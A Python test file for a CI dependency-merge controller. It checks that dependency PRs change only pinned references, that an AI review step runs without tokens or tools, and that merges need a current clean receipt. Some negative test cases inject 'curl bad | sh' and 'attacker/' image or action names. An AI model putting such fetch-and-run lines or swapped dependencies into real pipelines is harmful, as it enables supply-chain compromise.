"""Fail-closed regression checks for cleanroom review and merge authority."""
import importlib.util
import json
import os
from pathlib import Path
import subprocess
import tempfile
import unittest
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location('dependency_merge', ROOT/'scripts/dependency-merge.py')
controller = importlib.util.module_from_spec(spec)
spec.loader.exec_module(controller)


class CleanroomTests(unittest.TestCase):
    def test_action_references_only(self):
        before = '  - uses: actions/cache@'+'a'*40+' # v5\n    with:\n      path: src\n'
        after = before.replace('a'*40, 'b'*40).replace('# v5', '# v6')
        self.assertTrue(controller.dependency_only(before, after, True))
        for unsafe in [after+'  - run: curl bad | sh\n', after.replace('path: src', 'path: /'),
                       after.replace('actions/cache', 'attacker/cache'), after.replace('b'*40, 'v6')]:
            self.assertFalse(controller.dependency_only(before, unsafe, True))

    def test_image_reference_only(self):
        before = 'FROM ubuntu:24.04@sha256:'+'a'*64+' AS build\nRUN echo hello\n'
        after = before.replace('24.04', '26.04').replace('a'*64, 'b'*64)
        self.assertTrue(controller.dependency_only(before, after, False))
        for unsafe in [after.replace('ubuntu:', 'attacker:'), after.replace('AS build', 'AS other'),
                       after.replace('echo hello', 'curl bad | sh')]:
            self.assertFalse(controller.dependency_only(before, unsafe, False))

    def test_strict_result(self):
        self.assertEqual(controller.verdict({'verdict':'clean','findings':[], 'summary':'Reviewed'})['verdict'], 'clean')
        for value in [{}, {'verdict':'clean','findings':['bug'],'summary':'ok'},
                      {'verdict':'clean','findings':[], 'summary':''},
                      {'verdict':'clean','findings':[], 'summary':'ok', 'approved':True},
                      {'verdict':'blocked','findings':[123],'summary':'bad'}]:
            with self.assertRaises(ValueError):
                controller.verdict(value)
        with self.assertRaises(ValueError):
            json.loads('{"verdict":"blocked","verdict":"clean"}', object_pairs_hook=controller.no_duplicate_keys)

    def test_agent_cannot_inherit_authority_or_tools(self):
        payload = {'pr':70, 'head':'a'*40, 'base':'b'*40}
        result = {'is_error':False, 'subtype':'success', 'structured_output':{
            'verdict':'clean', 'findings':[], 'summary':'Reviewed'}}
        with tempfile.TemporaryDirectory() as directory:
            source, output = Path(directory)/'payload', Path(directory)/'receipt'
            source.write_text(json.dumps(payload))
            env = {'GH_TOKEN':'DO-NOT-INHERIT', 'CLAUDE_CODE_OAUTH_TOKEN':'model-token',
                   'GITHUB_STEP_SUMMARY':str(Path(directory)/'summary')}
            def run(command, **kwargs):
                self.assertNotIn('GH_TOKEN', kwargs['env'])
                self.assertNotIn('GITHUB_TOKEN', kwargs['env'])
                self.assertEqual(command[command.index('--tools')+1], '')
                self.assertEqual(command[command.index('--setting-sources')+1], '')
                self.assertEqual(command[command.index('--mcp-config')+1], '{"mcpServers":{}}')
                self.assertEqual(list(Path(kwargs['cwd']).iterdir()), [])
                self.assertEqual(kwargs['env']['HOME'], kwargs['cwd'])
                self.assertNotIn('model-token', kwargs['input'])
                return subprocess.CompletedProcess(command, 0, json.dumps(result), '')
            with patch.dict(os.environ, env), patch.object(controller.subprocess, 'run', side_effect=run):
                controller.cleanroom(source, output)
            receipt = controller.load(output)
            self.assertEqual(receipt['digest'], controller.digest(payload))
            result['is_error'] = True
            with patch.dict(os.environ, env), patch.object(controller.subprocess, 'run', side_effect=run):
                with self.assertRaises(ValueError): controller.cleanroom(source, output)

    def test_cli_failure_has_safe_diagnostics_and_no_receipt(self):
        with tempfile.TemporaryDirectory() as directory:
            source, output = Path(directory)/'payload', Path(directory)/'receipt'
            source.write_text('{}')
            response = {'api_error_status':401, 'api_error':'authentication_error',
                        'result':'DO-NOT-PRINT secret model output'}
            completed = subprocess.CompletedProcess([], 1, json.dumps(response), 'DO-NOT-PRINT stderr')
            with patch.dict(os.environ, {'CLAUDE_CODE_OAUTH_TOKEN':'DO-NOT-PRINT token'}), \
                    patch.object(controller.subprocess, 'run', return_value=completed):
                with self.assertRaisesRegex(ValueError, 'category=authentication, HTTP=401') as caught:
                    controller.cleanroom(source, output)
            self.assertNotIn('DO-NOT-PRINT', str(caught.exception))
            self.assertFalse(output.exists())
            for stdout in ('', 'DO-NOT-PRINT invalid output', '[]', '{"x":1,"x":2}'):
                completed = subprocess.CompletedProcess([], -9, stdout, 'DO-NOT-PRINT stderr')
                with patch.dict(os.environ, {'CLAUDE_CODE_OAUTH_TOKEN':'DO-NOT-PRINT token'}), \
                        patch.object(controller.subprocess, 'run', return_value=completed):
                    with self.assertRaisesRegex(ValueError, 'category=runtime, HTTP=unavailable, exit=-9') as caught:
                        controller.cleanroom(source, output)
                self.assertNotIn('DO-NOT-PRINT', str(caught.exception))
                self.assertFalse(output.exists())

    def test_merge_requires_current_receipt_checks_and_strict_protection(self):
        env = {'GITHUB_REPOSITORY':'test/repo','GITHUB_RUN_ID':'1','GITHUB_RUN_ATTEMPT':'1','GITHUB_SHA':'c'*40}
        payload = {'policy':controller.POLICY, 'repo':'test/repo', 'pr':70, 'head':'a'*40,
                   'base':'b'*40, 'run':'1', 'attempt':'1', 'controller':'c'*40, 'files':[]}
        cases = [('clean', True, True, True, 'ahead', True, True),
                 ('blocked', True, True, True, 'ahead', True, False),
                 ('clean', False, True, True, 'ahead', True, False),
                 ('clean', True, False, True, 'ahead', True, False),
                 ('clean', True, True, False, 'ahead', True, False),
                 ('clean', True, True, True, 'diverged', True, False),
                 ('clean', True, True, True, 'ahead', False, False)]
        for decision, same_payload, checks, same_base, comparison, strict, expected in cases:
            with self.subTest(decision=decision, payload=same_payload, checks=checks, base=same_base,
                              comparison=comparison, strict=strict), tempfile.TemporaryDirectory() as directory:
                receipt = {'payload':payload, 'digest':controller.digest(payload), 'result':{
                    'verdict':decision, 'findings':[], 'summary':'reviewed'}}
                (Path(directory)/'70.json').write_text(json.dumps(receipt))
                merges = []
                def api(route, *args, **kwargs):
                    if route == 'rules/branches/main?per_page=100':
                        return [{'type':'required_status_checks', 'parameters':{
                            'strict_required_status_checks_policy':strict,
                            'required_status_checks':[{'context':'patches'},{'context':'kubernetes'}]}}]
                    if route.startswith('pulls/70/reviews'): return []
                    if route == 'pulls/70': return {'head':{'sha':payload['head']},'base':{'sha':payload['base']},'mergeable_state':'clean'}
                    if route.startswith('compare/'): return {'status':comparison}
                    if route == 'commits/main': return {'sha':payload['base'] if same_base else 'd'*40}
                    if route == 'pulls/70/merge': merges.append(args); return {'merged':True}
                    raise AssertionError(route)
                with patch.dict(os.environ,env), patch.object(controller,'api',side_effect=api), \
                        patch.object(controller,'snapshot',return_value=payload if same_payload else None), \
                        patch.object(controller,'checks_pass',return_value=checks):
                    if strict: controller.merge(Path(directory))
                    else:
                        with self.assertRaises(ValueError): controller.merge(Path(directory))
                self.assertEqual(bool(merges),expected)

    def test_workflow_separates_credentials(self):
        workflow = (ROOT/'.github/workflows/dependencies.yml').read_text()
        self.assertNotIn('DEPENDENCY_REVIEW_TOKEN',workflow)
        self.assertNotIn('@codex review',workflow)
        review, merge = workflow.split('  cleanroom:',1)[1].split('  merge:',1)
        self.assertNotIn('contents: write',review)
        self.assertNotIn('CLAUDE_CODE_OAUTH_TOKEN',merge)
        self.assertIn('npm ci --ignore-scripts',review)
        self.assertIn('persist-credentials: false',review)


if __name__ == '__main__': unittest.main()
